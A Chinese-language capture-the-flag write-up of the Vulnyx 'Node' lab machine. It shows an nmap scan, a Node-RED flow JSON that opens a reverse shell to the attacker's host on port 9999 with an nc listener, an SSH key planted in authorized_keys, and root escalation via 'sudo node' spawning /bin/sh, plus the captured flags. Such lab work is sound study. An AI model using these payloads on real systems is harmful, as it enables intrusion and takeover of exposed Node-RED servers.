---
date: 2024-11-20T16:49:57+08:00
title : 'Vulnyx-Node'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80,1880 192.168.31.58 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.56 (Debian)
1880/tcp open  http    Node.js Express framework
|_http-title: Node-RED
|_http-cors: GET POST PUT DELETE
MAC Address: 08:00:27:1E:69:DD (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 5.0 - 5.5 (98%), Linux 4.15 - 5.8 (97%), Linux 5.0 - 5.4 (94%), Linux 3.2 - 4.9 (94%), Linux 2.6.32 - 3.10 (93%), Linux 5.4 (93%), Linux 2.6.32 (93%), Linux 5.3 - 5.4 (92%), Synology DiskStation Manager 5.2-5644 (92%), Linux 3.4 - 3.10 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

gobuster 爆破没有任何收获

选择导入

```text
$ git clone https://github.com/valkyrix/Node-Red-Reverse-Shell.git
$ cat node-red-reverse-shell.json
[{"id":"7235b2e6.4cdb9c","type":"tab","label":"Flow 1"},{"id":"d03f1ac0.886c28","type":"tcp out","z":"7235b2e6.4cdb9c","host":"","port":"","beserver":"reply","base64":false,"end":false,"name":"","x":786,"y":350,"wires":[]},{"id":"c14a4b00.271d28","type":"tcp in","z":"7235b2e6.4cdb9c","name":"","server":"client","host":"192.168.31.230","port":"9999","datamode":"stream","datatype":"buffer","newline":"","topic":"","base64":false,"x":281,"y":337,"wires":[["4750d7cd.3c6e88"]]},{"id":"4750d7cd.3c6e88","type":"exec","z":"7235b2e6.4cdb9c","command":"","addpay":true,"append":"","useSpawn":"false","timer":"","oldrc":false,"name":"","x":517,"y":362.5,"wires":[["d03f1ac0.886c28"],["d03f1ac0.886c28"],["d03f1ac0.886c28"]]}]

$ nc -lvnp 9999
```

点击部署

```text
[object Object]id
uid=1000(dev) gid=1000(dev) grupos=1000(dev)

[object Object]cat user.txt
7af9fe48030ae8afab06e30ee132d9b4

[object Object]sudo -l
Matching Defaults entries for dev on node:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User dev may run the following commands on node:
    (root) NOPASSWD: /usr/bin/node
```

我这里直接提权并不能成功拿到一个root权限的shell

所以我们需要拿到正常交互的shell

我们在本机上准备一个一套公私钥，改一下公钥的主机名

```text
[object Object]mkdir .ssh
[object Object]echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCSxksljU9VKFVDD9scjvavUjZuMchS5VWcSyIb+b//+tvy7oJULtyEEe5kzHmubSjnwU/x+z2z6zqybQD/c6lVqFpMawy1pWRyDRm5Y5RJKXWXTddf/TEuJ/IRASlpTeXT+flOQpTgBV++oeZ3jqGGF0WE78/9Mj1CeuSlcd44wZxnz5I4Um/1J1JBjoa1O+I2nJ8u+f+AcQ1Feua1y6HG9lh2Hi6ur4B7yaiFt4iu3U3NCsAlVgya475QHoa9aVrlDmcuF3UIGZy7DTJFMugYMp3bY70W2iXNloFhB9U3keamvXdeOaT3G3eEVb7fdYf1oeiqyCDT7AGX/KQy7KMKAlbI88yxTFZCpgBTPmIFdE+WLZQ/D6641eg1CGH+QZJnDILp8o4lJl8rNoHj/xxQ+s+Xs6Gn/yAqcgZVXXQYSunqJurt4/qGf+KLY1Srf/KTXS2INjvZx0dkoSFXEkR7UDE0hayJUID0SQ2C+SksDX8gEK2ZdfxW+P1ZAs+tmHs= dev@node" > .ssh/authorized_keys

$ ssh -i id_rsa dev@192.168.31.58
Linux node 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64
Last login: Tue May 16 22:41:07 2023 from 192.168.1.10
dev@node:~$ id
uid=1000(dev) gid=1000(dev) grupos=1000(dev)

dev@node:~$ sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
# bash
root@node:/home/dev# id
uid=0(root) gid=0(root) grupos=0(root)

root@node:~# cat root.txt
022f2cdb73481093671bd0478637826e
```
